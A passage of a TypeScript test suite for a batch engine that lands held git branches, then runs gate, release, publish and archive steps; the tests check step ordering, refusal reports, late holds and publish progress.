    const kids = [meta('m'), meta('a', { masterId: 'm', createdAt: 2 }), meta('b', { masterId: 'm', createdAt: 3 }), meta('c', { masterId: 'm', createdAt: 4 })]
    const holdAll = (b: Batches, w: ReturnType<typeof world>): void => {
      b.setRules('m', { land: 'all-at-once' })
      for (const [i, id] of ['a', 'b', 'c'].entries()) b.hold(w.sessions.get(id)!, { cwd: `/wt-${id}`, branch: `feat-${id}`, target: 'master', push: true, subjects: [`${id}: did it`], head: C(i + 1) })
    }
    const w = world({ children: kids })
    w.registry.hasCompletedTurn = () => true
    const b = w.make({
      landHeld: async (_t, h) => {
        if (h.branch !== 'feat-c') throw new MergeRefusalFor(`the typecheck failed on ${h.branch} once it was rebased onto master`)
        return { sha: h.head, merged: true, pushed: true, rebased: false }
      }
    })
    holdAll(b, w)
    await b.review('m')
    expect(b.get('m').landed).toEqual(['c'])
    expect(b.get('m').held).toEqual(['a', 'b'])
    expect(w.reports).toHaveLength(1)
    expect(w.reports[0].text).toContain('The batch could not land 2 held branches; they stay held.\n- feat-a: the typecheck failed on feat-a once it was rebased onto master\n- feat-b: the typecheck failed on feat-b once it was rebased onto master\nEach thread puts its own right as the reason says (a rebase, or its access or link back) and calls merge_branch again; the batch finishes once every thread is done.')

    // Merged here with the push refused: the target moved and origin did not. The pass stops, and the hold keeps the
    // commit that was rebased and checked, so the next pass merges that one and rebases nothing.
    const w2 = world({ children: kids })
    w2.registry.hasCompletedTurn = () => true
    const tried: string[] = []
    let pushes = false
    const b2 = w2.make({
      landHeld: async (_t, h, opts) => {
        tried.push(`${h.branch}@${h.head.slice(0, 4)}`)
        if (h.branch === 'feat-a' && !pushes) {
          // Rebased, its step green, the hold told, and then the push refused.
          opts.checked(C(9))
          const err = new MergeRefusalFor('merged feat-a into master, but git push origin master failed: rejected')
          err.merged = true
          throw err
        }
        return { sha: h.head, merged: true, pushed: true, rebased: false }
      }
    })
    holdAll(b2, w2)
    await b2.review('m')
    expect(tried).toEqual(['feat-a@1111'])
    expect(b2.get('m').held).toEqual(['a', 'b', 'c'])
    // The words fit what went wrong: nothing to rebase, the push to put right, and what was never tried named as such.
    expect(w2.reports[0].text).toContain(
      "The batch's merge of feat-a failed: merged feat-a into master, but git push origin master failed: rejected. The pass stopped at feat-a: put that right in /repo (the push, or the state of master), then set the rules again with batch_rules (the same steps will do) to run the batch's end again. Not tried, still held: feat-b, feat-c."
    )
    expect(w2.reports[0].text).not.toContain('Rebase')
    pushes = true
    b2.setRules('m', { summary: 'again' })
    await until(() => b2.get('m').finishedAt !== null)
    expect(tried).toEqual(['feat-a@1111', 'feat-a@9999', 'feat-b@2222', 'feat-c@3333'])
    expect(b2.get('m').landed).toEqual(['a', 'b', 'c'])
  })

  it('all at once: a branch that did not apply and a later one whose push was refused: each named with its own way on, the ones after the stop named as not tried', async () => {
    const C = (n: number): string => `${n}`.repeat(40)
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', createdAt: 2 }), meta('b', { masterId: 'm', createdAt: 3 }), meta('c', { masterId: 'm', createdAt: 4 })] })
    w.registry.hasCompletedTurn = () => true
    const tried: string[] = []
    const b = w.make({
      landHeld: async (_t, h) => {
        tried.push(h.branch)
        if (h.branch === 'feat-a') throw new MergeRefusalFor('rebasing feat-a onto master hit conflicts in x.ts')
        throw Object.assign(new MergeRefusalFor('merged feat-b into master, but git push origin master failed: rejected'), { merged: true as const })
      }
    })
    b.setRules('m', { land: 'all-at-once' })
    for (const [i, id] of ['a', 'b', 'c'].entries()) b.hold(w.sessions.get(id)!, { cwd: `/wt-${id}`, branch: `feat-${id}`, target: 'master', push: true, subjects: [], head: C(i + 1) })
    await b.review('m')
    expect(tried).toEqual(['feat-a', 'feat-b'])
    expect(b.get('m').held).toEqual(['a', 'b', 'c'])
    expect(b.get('m').landed).toEqual([])
    const text = w.reports[0].text
    expect(text).toContain('The batch could not land 2 held branches; they stay held.\n- feat-a: rebasing feat-a onto master hit conflicts in x.ts\n- feat-b: merged feat-b into master, but git push origin master failed: rejected\n')
    expect(text).toContain('Its thread puts it right as the reason says (a rebase, or its access or link back) and calls merge_branch again; the batch finishes once every thread is done. The pass stopped at feat-b: put that right in /repo')
    expect(text).toContain('Not tried, still held: feat-c.')
    expect(text).not.toContain('landed')
  })

  it("all at once: a thread that calls merge_branch again while its held branch lands keeps the newer hold: the landing is recorded, and the next pass lands the new one", async () => {
    const C = (n: number): string => `${n}`.repeat(40)
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    let pass = 0
    const tried: string[] = []
    const order: string[] = []
    w.setOutcome((o) => (order.push(o.step), {}))
    const setArchived = w.registry.setArchived!
    w.registry.setArchived = async (id, archived) => (order.push(`archive ${id}`), setArchived(id, archived))
    // The branch is read after the merge (has it moved past the held commit?): the thread's next hold arrives in that wait.
    let b!: Batches
    b = w.make({
      landHeld: async (_t, h) => (tried.push(h.head.slice(0, 4)), order.push(`land ${h.head.slice(0, 4)}`), { sha: h.head, merged: true, pushed: true, rebased: false }),
      revParse: async (_cwd, ref) => {
        if (ref === 'feat-a' && pass++ === 0) b.hold(w.sessions.get('a')!, { cwd: '/wt-a', branch: 'feat-a', target: 'master', push: true, subjects: ['a: more'], head: C(2) })
        return C(1)
      }
    })
    b.setRules('m', { land: 'all-at-once', then: 'archive-children' })
    b.hold(w.sessions.get('a')!, { cwd: '/wt-a', branch: 'feat-a', target: 'master', push: true, subjects: ['a: one'], head: C(1) })
    await b.review('m')
    await until(() => b.get('m').finishedAt !== null)
    // The first hold landed and was recorded; the second was not thrown away with it, and the pass it armed landed it.
    // Nothing was gated, released or archived between the two: the steps ran once, after the newer hold was in.
    expect(order).toEqual(['land 1111', 'land 2222', 'gate', 'release', 'archive a'])
    expect(tried).toEqual(['1111', '2222'])
    expect(b.get('m').held).toEqual([])
    expect(w.rows.a.map((e) => (e as { message?: string }).message)).toEqual(['Merged by the batch: feat-a → master at 1111111111, pushed', 'Merged by the batch: feat-a → master at 2222222222, pushed. feat-a has commits after it: they were not checked and did not land'])
  })

  it("all at once: a thread that holds its first branch after the pass began is landed before any later step runs, and is not archived with its hold still out", async () => {
    const C = (n: number): string => `${n}`.repeat(40)
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', createdAt: 2 }), meta('b', { masterId: 'm', createdAt: 3 })] })
    const order: string[] = []
    w.setOutcome((o) => (order.push(o.step), {}))
    const setArchived = w.registry.setArchived!
    w.registry.setArchived = async (id, archived) => (order.push(`archive ${id}`), setArchived(id, archived))
    let first = true
    let b!: Batches
    b = w.make({
      landHeld: async (_t, h) => (order.push(`land ${h.branch}`), { sha: h.head, merged: true, pushed: true, rebased: false }),
      // While the pass reads a's branch after its merge, b (done, with nothing held until now) lands and is held.
      revParse: async (_cwd, ref) => {
        if (ref === 'feat-a' && first) {
          first = false
          b.hold(w.sessions.get('b')!, { cwd: '/wt-b', branch: 'feat-b', target: 'master', push: true, subjects: ['b: late'], head: C(2) })
        }
        return ref === 'feat-a' ? C(1) : C(2)
      }
    })
    b.setRules('m', { land: 'all-at-once', then: 'archive-children' })
    b.hold(w.sessions.get('a')!, { cwd: '/wt-a', branch: 'feat-a', target: 'master', push: true, subjects: ['a: one'], head: C(1) })
    await b.review('m')
    await until(() => b.get('m').finishedAt !== null)
    expect(order).toEqual(['land feat-a', 'land feat-b', 'gate', 'release', 'archive a', 'archive b'])
    expect(b.get('m').held).toEqual([])
  })

  it('all at once: a branch held after the land step closed takes the place of a step still waiting its turn; one held while a step runs lets it finish and defers the rest, and its thread is not archived with its hold out', async () => {
    const C = (n: number): string => `${n}`.repeat(40)
    const kids = [meta('m'), meta('a', { masterId: 'm', createdAt: 2 }), meta('b', { masterId: 'm', createdAt: 3 })]
    const holdOf = (id: string, n: number) => ({ cwd: `/wt-${id}`, branch: `feat-${id}`, target: 'master', push: true, subjects: [`${id}: did it`], head: C(n) })

    // 1. The gate waits in the queue behind another job when b is held: its turn comes and it does not run.
    const w = world({ children: kids })
    const order: string[] = []
    w.setOutcome((o) => (order.push(o.step), {}))
    const setArchived = w.registry.setArchived!
    w.registry.setArchived = async (id, archived) => (order.push(`archive ${id}`), setArchived(id, archived))
    const queue = new GateQueue()
    let free = (): void => {}
    // Another batch of this repo: in its line, so the gate waits behind it.
    void queue.run('another batch', () => new Promise<void>((r) => (free = r)), undefined, undefined, undefined, undefined, { line: await lineOf('/repo') })
    const b = w.make({ queue, landHeld: async (_t, h) => (order.push(`land ${h.branch}`), { sha: h.head, merged: true, pushed: true, rebased: false }) })
    b.setRules('m', { land: 'all-at-once', then: 'archive-children' })
    b.hold(w.sessions.get('a')!, holdOf('a', 1))
    void b.review('m')
    await until(() => steps(b.get('m')).gate[0] === 'running')
    expect(steps(b.get('m')).land[0]).toBe('passed')
    b.hold(w.sessions.get('b')!, holdOf('b', 2))
    free()
    await until(() => b.get('m').finishedAt !== null)
    // The gate and the release ran once, on the head that has both; nothing was archived before b was in.
    expect(order).toEqual(['land feat-a', 'land feat-b', 'gate', 'release', 'archive a', 'archive b'])
    expect(b.get('m').held).toEqual([])
    expect(w.reports.map((r) => r.status)).toEqual(['done'])

    // 2. b is held while the gate runs: the gate finishes, the release does not start, and the next pass runs both again.
    const w2 = world({ children: kids })
    const order2: string[] = []
    let letGo = (): void => {}
    const held = new Promise<void>((r) => (letGo = r))
    let gates = 0
    const b2 = w2.make({
      landHeld: async (_t, h) => (order2.push(`land ${h.branch}`), { sha: h.head, merged: true, pushed: true, rebased: false }),
      runGate: async (o) => {
        order2.push(o.step)
        if (o.step === 'gate' && gates++ === 0) await held
        return { ok: true, log: o.step === 'gate' ? '✓ typecheck 1s passed' : 'released v277 (tag release-277, package.json 1.0.277)', ms: 1000, exitCode: 0 }
      }
    })
    b2.setRules('m', { land: 'all-at-once' })
    b2.hold(w2.sessions.get('a')!, holdOf('a', 1))
    void b2.review('m')
    await until(() => order2.includes('gate'))
    b2.hold(w2.sessions.get('b')!, holdOf('b', 2))
    letGo()
    await until(() => b2.get('m').finishedAt !== null)
    expect(order2).toEqual(['land feat-a', 'gate', 'land feat-b', 'gate', 'release'])

    // 3. b is held while the last step runs: the batch is not called done, and b is not archived, until b is in.
    const w3 = world({ children: kids })
    const order3: string[] = []
    const archive3 = w3.registry.setArchived!
    w3.registry.setArchived = async (id, archived) => (order3.push(`archive ${id}`), archive3(id, archived))
    let letGo3 = (): void => {}
    const held3 = new Promise<void>((r) => (letGo3 = r))
    let releases = 0
    const b3 = w3.make({
      landHeld: async (_t, h) => (order3.push(`land ${h.branch}`), { sha: h.head, merged: true, pushed: true, rebased: false }),
      runGate: async (o) => {
        order3.push(o.step)
        if (o.step === 'release' && releases++ === 0) await held3
        return { ok: true, log: o.step === 'gate' ? '✓ typecheck 1s passed' : 'released v277 (tag release-277, package.json 1.0.277)', ms: 1000, exitCode: 0 }
      }
    })
    b3.setRules('m', { land: 'all-at-once', then: 'archive-children' })
    b3.hold(w3.sessions.get('a')!, holdOf('a', 1))
    void b3.review('m')
    await until(() => order3.includes('release'))
    b3.hold(w3.sessions.get('b')!, holdOf('b', 2))
    letGo3()
    await until(() => b3.get('m').finishedAt !== null)
    expect(order3).toEqual(['land feat-a', 'gate', 'release', 'land feat-b', 'gate', 'release', 'archive a', 'archive b'])
    expect(w3.reports.map((r) => r.status)).toEqual(['done'])
  })

  it('all at once: a branch held while the first thread is being archived, or while the publish reads the head, is landed before either goes on', async () => {
    const C = (n: number): string => `${n}`.repeat(40)
    const kids = [meta('m'), meta('a', { masterId: 'm', createdAt: 2 }), meta('b', { masterId: 'm', createdAt: 3 })]
    const holdOf = (id: string, n: number) => ({ cwd: `/wt-${id}`, branch: `feat-${id}`, target: 'master', push: true, subjects: [`${id}: did it`], head: C(n) })

    // b holds its branch while a is being archived: b is not archived, the batch is not called done, and b lands first.
    const w = world({ children: kids })
    const order: string[] = []
    w.setOutcome((o) => (order.push(o.step), {}))
    const setArchived = w.registry.setArchived!
    let b!: Batches
    let late = true
    w.registry.setArchived = async (id, archived) => {
      order.push(`archive ${id}`)
      if (late) {
        late = false
        b.hold(w.sessions.get('b')!, holdOf('b', 2))
      }
      return setArchived(id, archived)
    }
    b = w.make({ landHeld: async (_t, h) => (order.push(`land ${h.branch}`), { sha: h.head, merged: true, pushed: true, rebased: false }) })
    b.setRules('m', { land: 'all-at-once', then: 'archive-children' })
    b.hold(w.sessions.get('a')!, holdOf('a', 1))
    await b.review('m')
    await until(() => b.get('m').finishedAt !== null)
    expect(order).toEqual(['land feat-a', 'gate', 'release', 'archive a', 'land feat-b', 'gate', 'release', 'archive b'])
    expect(w.reports.map((r) => r.status)).toEqual(['done'])
    expect((w.rows.m ?? []).filter((e) => (e as { message?: string }).message?.startsWith('Batch done'))).toHaveLength(1)

    // b holds its branch while the publish reads the head it would ship: no publish starts on a head without b.
    const w2 = world({ children: kids })
    const order2: string[] = []
    w2.setOutcome((o) => (order2.push(o.step), {}))
    let b2!: Batches
    let late2 = true
    b2 = w2.make({
      landHeld: async (_t, h) => (order2.push(`land ${h.branch}`), { sha: h.head, merged: true, pushed: true, rebased: false }),
      revParse: async (_cwd, ref) => {
        // The publish's read of the project branch (the gate and release read it at their turns too).
        if (ref === 'master' && late2 && order2.includes('release')) {
          late2 = false
          b2.hold(w2.sessions.get('b')!, holdOf('b', 2))
        }
        return ref === 'feat-b' ? C(2) : C(1)
      }
    })
    b2.setRules('m', { land: 'all-at-once', steps: [S.land, S.gate, S.release, S.publish] })
    b2.hold(w2.sessions.get('a')!, holdOf('a', 1))
    void b2.review('m')
    await until(() => w2.publish.calls.length === 1)
    // One publish, started only after b was in and the gate and release had run again.
    expect(order2).toEqual(['land feat-a', 'gate', 'release', 'land feat-b', 'gate', 'release'])
    expect(b2.get('m').held).toEqual([])
    b2.dispose()
  })

  it('all at once: batch_gate and the each-landing steps never give way to a held branch: holds are what they run beside', async () => {
    const w = world()
    const b = w.make({ shell: sh })
    b.setRules('m', { land: 'as-they-finish', steps: [S.land, shell('dev', 'true', { when: 'each-landing' }), S.gate, S.release] })
    b.landed(w.landed('a'))
    await until(() => steps(b.get('m')).dev[0] === 'passed')
    // The rules change to all at once and b is held, still out: the master's early gate runs all the same.
    b.setRules('m', { land: 'all-at-once' })
    w.set('b', { status: 'running' })
    b.hold(w.sessions.get('b')!, { cwd: '/wt-b', branch: 'feat-b', target: 'master', push: true, subjects: [], head: 'c0ffee0000000000000000000000000000000000' })
    expect(await b.gate(w.sessions.get('m')!)).toMatch(/^Started: Gate/)
    await until(() => steps(b.get('m')).release[0] === 'passed')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(b.get('m').held).toEqual(['b'])
  })

  it('all at once: the engine closing reaches a held landing in flight through its signal, and nothing of it is recorded', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    let signal: AbortSignal | null = null
    let finish = (): void => {}
    const b = w.make({
      landHeld: (_t, h, opts) => {
        signal = opts.signal
        return new Promise((resolve) => (finish = () => resolve({ sha: h.head, merged: true, pushed: true, rebased: false })))
      }
    })
    b.setRules('m', { land: 'all-at-once' })
    b.hold(w.sessions.get('a')!, { cwd: '/wt-a', branch: 'feat-a', target: 'master', push: true, subjects: [], head: 'c0ffee0000000000000000000000000000000000' })
    const review = b.review('m')
    await until(() => signal !== null)
    expect(signal!.aborted).toBe(false)
    b.dispose()
    expect(signal!.aborted).toBe(true)
    finish()
    await review
    expect(w.rows.a ?? []).toEqual([])
    expect(w.reports).toEqual([])
    // The stored row still holds it, with the land step open: the next boot lands it again.
    const stored = JSON.parse(w.store.getSetting('batch:m')!)
    expect(stored.held).toEqual(['a'])
    expect(stored.steps[0].status).toBe('running')
  })

  it('all at once: a branch another host pushed is merged from origin as it was held, never through the landing here; a thread that is gone falls back to the plain merge', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const fromOrigin: string[] = []
    const viaLanding: string[] = []
    const b = w.make({
      remote,
      landHeld: async (_t, h) => (viaLanding.push(h.branch), { sha: h.head, merged: true, pushed: true, rebased: false }),
      mergeFromOrigin: async (_cwd, branch) => (fromOrigin.push(branch), { sha: 'beef000000000000', merged: true, pushed: true }),
      fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false })
    })
    b.setRules('m', { land: 'all-at-once' })
    b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'ask', branch: 'far-branch', target: 'master', subjects: [], sha: 'beef000000000000000000000000000000000000' })
    b.hold(w.sessions.get('a')!, { cwd: '/wt-a', branch: 'near', target: 'master', push: true, subjects: [], head: 'c0ffee0000000000000000000000000000000000' })
    // A hold whose thread the registry no longer knows.
    const get = w.registry.get
    w.registry.get = (id) => (id === 'a' ? null : get(id))
    await b.review('m')
    expect(fromOrigin).toEqual(['far-branch'])
    expect(viaLanding).toEqual([])
    expect(w.merges.map((m) => m.branch)).toEqual(['near'])
  })

  it('an errored or stopped child blocks: blocked names it, the master is told once, nothing runs, the batch stays open', async () => {
    const w = world()
    const b = w.make()
    b.landed(w.landed('a'))
    w.set('b', { status: 'error' })
    await b.review('m')
    await b.review('m')
    expect(b.get('m').blocked).toEqual({ sessionId: 'b', why: 'errored' })
    expect(w.reports).toEqual([{ to: 'm', status: 'blocked', text: expect.stringContaining('batch thread "T b" (b) errored') }])
    expect(w.marks).toEqual(['m'])
    expect(w.runs).toHaveLength(0)
    expect(b.open('m')).toBe(true)
    w.set('b', { status: 'stopped' })
    await b.review('m')
    expect(b.get('m').blocked).toEqual({ sessionId: 'b', why: 'stopped' })
    expect(w.reports.map((r) => r.status)).toEqual(['blocked', 'blocked'])
    // Archiving it clears the block and the batch ends.
    await w.registry.setArchived!('b', true)
    await b.review('m')
    expect(b.get('m').blocked).toBeNull()
    expect(w.reports.at(-1)?.status).toBe('done')
  })

  it('a red gate fails the step, tells the master, runs nothing after; a child moving again re-arms, and a landing re-opens the steps', async () => {
    const w = world()
    const b = w.make()
    w.setOutcome((o) => (o.step === 'gate' ? { ok: false, log: '✓ typecheck 12s passed\n✗ vitest 40s failed\nFAIL x.test.ts' } : {}))
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    // The step's detail is the failing step and its first error line, no duration; the master gets the long sentence.
    expect(steps(b.get('m')).gate).toEqual(['failed', 'vitest: x.test.ts'])
    expect(w.reports[0].text).toContain("The batch's gate FAILED at vitest in 1m 12s; nothing was tagged.")
    expect(steps(b.get('m')).release).toEqual(['pending', ''])
    expect(w.reports.map((r) => r.status)).toEqual(['failed'])
    expect(w.reports[0].text).toContain('FAIL x.test.ts')
    expect(b.open('m')).toBe(false)
    expect(w.runs).toHaveLength(1)
    // Nothing changed: no second run.
    await b.review('m')
    expect(w.runs).toHaveLength(1)
    // A child runs again and lands: the gate runs once more.
    w.set('b', { status: 'running' })
    await b.review('m')
    expect(b.open('m')).toBe(true)
    w.setOutcome(() => ({}))
    b.landed(w.landed('b'))
    w.set('b', { status: 'idle' })
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'gate', 'release'])
    expect(steps(b.get('m'))).toMatchObject({ gate: ['passed', expect.any(String)], release: ['passed', 'release-277 tagged'] })
  })

  it("a red gate step's detail reads the step's printed tail first, the notice carries the same words, and fail() keeps it", async () => {
    const w = world()
    const b = w.make()
    const log = [
      'gate: commit tier, 3 steps: typecheck, vitest, build',
      '✓ typecheck 12s passed',
      '✗ vitest 40s failed',
      '',
      '--- vitest (last lines) ---',
      ' ❯ src/x.test.ts (3 tests | 1 failed) 40ms',
      ' FAIL  src/x.test.ts > suite > name',
      'AssertionError: expected 1 to be 2',
      '--- end vitest ---',
      '',
      'gate failed: vitest in 1m 12s'
    ].join('\n')
    w.setOutcome((o) => (o.step === 'gate' ? { ok: false, log, firstError: 'src/early.ts(1,1): error TS2322: early' } : {}))
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    const detail = 'vitest: src/x.test.ts > suite > name'
    expect(steps(b.get('m')).gate).toEqual(['failed', detail])
    const notice = w.rows['m'].find((e) => e.type === 'notice' && e.kind === 'gate')
    expect(notice).toMatchObject({ message: 'Gate failed on master, at vitest', gate: { ok: false, detail } })
    expect(w.reports[0].text).toContain("The batch's gate FAILED at vitest")
  })

  it("keeps when the batch was last all done through the next pass's landing, the edge a pass counts from", async () => {
    const w = world()
    const b = w.make()
    expect(b.passFloor('m')).toBeNull()
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a', 'feat-a', ['a: one']))
    await b.review('m')
    expect(b.get('m').finishedAt).toBe(1000)
    expect(b.passFloor('m')).toBe(1000)
    // The next pass: its landing clears the end's own time, never the edge.
    w.tick(500)
    w.set('b', { status: 'running' })
    await b.review('m')
    b.landed(w.landed('b', 'feat-b', ['b: two']))
    expect(b.get('m').finishedAt).toBeNull()
    expect(b.passFloor('m')).toBe(1000)
    expect(b.peek('m').doneAt).toBe(1000)
    w.set('b', { status: 'idle' })
    await b.review('m')
    expect(b.passFloor('m')).toBe(1500)
    // A host started again reads the same edge from the stored row, before the batch is loaded.
    expect(w.make().passFloor('m')).toBe(1500)
  })

  it('notes when a batch with no end to run comes to rest, once a rest', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', status: 'idle', updatedAt: 900 })] })
    const b = w.make()
    await b.review('m')
    expect(b.get('m').finishedAt).toBe(1000)
    // The thread works again and rests with nothing landed: no end runs, and the rest is still noted.
    w.tick(500)
    w.set('a', { status: 'running', updatedAt: 1400 })
    await b.review('m')
    expect(b.passFloor('m')).toBe(1000)
    w.set('a', { status: 'idle', updatedAt: 1450 })
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(b.passFloor('m')).toBe(1500)
    // The same rest looked at again later keeps its time.
    w.tick(300)
    await b.review('m')
    expect(b.passFloor('m')).toBe(1500)
  })

  it('notes the rest of a batch whose last thread failed, so the next pass starts after it', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', status: 'idle', updatedAt: 800 }), meta('b', { masterId: 'm', createdAt: 2, status: 'running', updatedAt: 900 })] })
    const b = w.make()
    await b.review('m')
    expect(b.passFloor('m')).toBeNull()
    // A paused thread is live: the batch is blocked on it and has not rested.
    w.set('b', { status: 'paused', updatedAt: 940 })
    await b.review('m')
    expect(b.get('m').blocked).toMatchObject({ sessionId: 'b', why: 'paused' })
    expect(b.passFloor('m')).toBeNull()
    // It fails and stays there: nothing is live, so the pass has ended, though the end is held.
    w.set('b', { status: 'error', updatedAt: 950 })
    await b.review('m')
    expect(b.get('m').blocked).toMatchObject({ sessionId: 'b', why: 'errored' })
    expect(b.passFloor('m')).toBe(1000)
    // Looked at again, the same rest keeps its time.
    w.tick(200)
    await b.review('m')
    expect(b.passFloor('m')).toBe(1000)
    // A new thread tomorrow: the pass is that thread alone, not the failed one with it.
    w.tick(300)
    w.set('c', meta('c', { masterId: 'm', createdAt: 1500, status: 'running', updatedAt: 1500 }))
    await b.review('m')
    expect(b.passFloor('m')).toBe(1000)
    const kids = ['a', 'b', 'c'].map((id) => passThread(w.registry.get(id)!))
    expect(passOf(kids, b.passFloor('m'))).toMatchObject({ done: 0, total: 1, all: 3 })
  })

  it('dates an archived landing by its landing, so an Archive done after the rest brings no thread into the next pass', async () => {
    const w = world()
    const b = w.make()
    w.set('b', { status: 'idle', updatedAt: 950 })
    b.landed(w.landed('a', 'feat-a', ['a: one']))
    await b.review('m')
    expect(b.passFloor('m')).toBe(1000)
    expect(b.archivedLandings('m')).toEqual([])
    // He presses Archive done later: the patch moves each thread's own time to now. b never landed.
    w.tick(4000)
    w.set('a', { archived: true, updatedAt: 5000 })
    w.set('b', { archived: true, updatedAt: 5000 })
    // A new pass: one thread at work.
    w.tick(500)
    w.set('c', meta('c', { masterId: 'm', createdAt: 5500, status: 'running', updatedAt: 5500 }))
    await b.review('m')
    const archived = b.archivedLandings('m')
    expect(archived).toEqual([{ id: 'a', title: 'T a', at: 1000 }])
    const pass = passOf([passThread(w.registry.get('c')!)], b.passFloor('m'))
    expect(pass).toMatchObject({ since: 1000, done: 0, total: 1 })
    // The percent's rule for an archived landing (eta/host.ts): work of this pass only when it landed after the pass began.
    expect(archived.filter((x) => x.at > pass.since!)).toEqual([])
  })

  it('a landing whose time was not kept is dated by the start of its thread', () => {
    const w = world()
    w.store.setSetting('batch:m', JSON.stringify({ masterId: 'm', steps: [], landed: ['a'] }))
    w.set('a', { archived: true, createdAt: 40, updatedAt: 9000 })
    expect(w.make().archivedLandings('m')).toEqual([{ id: 'a', title: 'T a', at: 40 }])
  })

  it("counts a master's Live Activity by the pass now on, and by the whole batch with no pass on", () => {
    const kids = [
      meta('a', { masterId: 'm', status: 'done', updatedAt: 800 }),
      meta('b', { masterId: 'm', status: 'idle', updatedAt: 900 }),
      meta('c', { masterId: 'm', status: 'idle', createdAt: 1100, updatedAt: 1300 }),
      meta('d', { masterId: 'm', status: 'running', createdAt: 1100, updatedAt: 1200 })
    ]
    // Two rested before the batch was last all done: the pass is the two since.
    expect(batchTally(kids, 1000, () => true)).toEqual({ done: 1, total: 2 })
    // Nothing live: no pass, so the whole batch, an idle thread done only once it has finished a turn.
    const rest = kids.map((k) => (k.id === 'd' ? { ...k, status: 'idle' as const } : k))
    expect(batchTally(rest, 1000, (id) => id !== 'd')).toEqual({ done: 3, total: 4 })
  })

  it('a landing after the end keeps what landed, reopens the steps after land, and runs them again on the new head', async () => {
    const w = world()
    const b = w.make()
    // Cycle one: b idles on a HELD without landing; a landed. The engine ends the batch with b left out.
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a', 'feat-a', ['a: one']))
    await b.review('m')
    expect(steps(b.get('m')).land).toEqual(['passed', '1 of 2 landed, 1 left out'])
    expect(b.get('m').finishedAt).toBe(1000)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    // b runs again and lands: the earlier landing stays, the steps reopen, and the end runs once more.
    w.set('b', { status: 'running' })
    await b.review('m')
    b.landed(w.landed('b', 'feat-b', ['b: two']))
    let state = b.get('m')
    expect(state.landed).toEqual(['a', 'b'])
    expect(steps(state)).toMatchObject({ land: ['running', '2 of 2 landed'], gate: ['pending', ''], release: ['pending', ''] })
    expect(state.finishedAt).toBeNull()
    expect(state.steps[0].log).toEqual(['feat-a landed', 'feat-b landed'])
    w.set('b', { status: 'idle' })
    await b.review('m')
    state = b.get('m')
    expect(steps(state).land).toEqual(['passed', '2 of 2 landed'])
    expect(w.runs.map((r) => [r.step, r.notes ?? ''])).toEqual([
      ['gate', ''],
      ['release', 'T m; a: one'],
      ['gate', ''],
      ['release', 'T m; a: one; b: two']
    ])
    expect(w.reports.map((r) => r.status)).toEqual(['done', 'done'])
    expect(w.reports[1].text).toContain('2 of 2 landed')
  })

  it('archive-children archives every done child at the end', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { then: 'archive-children', steps: [S.land] })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(w.sessions.get('a')?.archived).toBe(true)
    expect(w.sessions.get('b')?.archived).toBe(true)
    expect(w.sessions.get('m')?.archived).toBe(false)
    expect(w.reports[0].text).not.toMatch(/done threads? (is|are) archived/)
  })
})

describe('Batches: publish and deploy', () => {
  it("publish runs the Mac's job for the released commit, streams its lines, and passes; deploy then takes v1.0.N", async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { steps: FIVE })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a', 'feat-a', ['a: one']))
    const review = b.review('m')
    await flush()
    expect(w.publish.calls).toEqual([{ sessionId: 'm', args: { sha: 'c0ffee0000000000000000000000000000000000', branch: 'master', version: '1.0.277', notes: 'T m; a: one' } }])
    expect(steps(b.get('m')).publish).toEqual(['running', 'v1.0.277 on the Mac'])
    expect(b.get('m').steps[3].progress).toEqual({ done: 0, total: 9, label: 'pulling' })
    w.publish.line('== release v1.0.277 from /Users/x/temp-code')
    w.publish.line('phase – install skipped (lockfile unchanged)')
    w.publish.line('phase › gate')
    w.publish.line('phase › build')
    expect(b.get('m').steps[3].log).toEqual(['== release v1.0.277 from /Users/x/temp-code', 'phase – install skipped (lockfile unchanged)', 'phase › gate', 'phase › build'])
    expect(b.get('m').steps[3].progress).toEqual({ done: 1, total: 9, label: 'build' })
    w.publish.line('phase ✓ build 1m24s')
    w.publish.line('phase ✓ gate 1m11s')
    w.publish.line('phase › sign')
    expect(b.get('m').steps[3].progress).toEqual({ done: 3, total: 9, label: 'sign' })
    expect(await b.stopStep('m', 'publish')).toEqual({ stopped: true })
    expect(w.publish.stops).toEqual(['m'])
    for (const l of ['phase › pack', 'phase ✓ pack 15s', 'phase ✓ sign 2m40s', 'phase › upload', 'phase ✓ upload 48s', 'phase › feed', 'phase ✓ feed 6s']) w.publish.line(l)
    w.tick(283_000)
    // The step passes the moment the feed serves the release; the proofs run on after it.
    w.publish.line('phase ✓ total 4m12s 1.0.277')
    await flush()
    expect(steps(b.get('m')).publish).toEqual(['passed', 'v1.0.277 published in 4m43s'])
    expect(b.get('m').steps[3].progress).toEqual({ done: 9, total: 9 })
    expect(b.get('m').steps[3].log.at(-1)).toBe('== v1.0.277 published in 4m43s (gate 1m11s · build 1m24s · sign 2m40s · pack 15s · upload 48s · feed 6s)')
    for (const l of ['phase › update', 'phase ✓ update 31s', 'phase › proofs', 'phase ✓ proofs 3m2s']) w.publish.line(l)
    w.publish.finish({ ok: true, exit: 0, version: '1.0.277', text: 'Published 1.0.277 in 4m12s' })
    await flush()
    expect(b.get('m').steps[3].log.at(-1)).toBe('== the proofs after v1.0.277 are green in 3m02s')
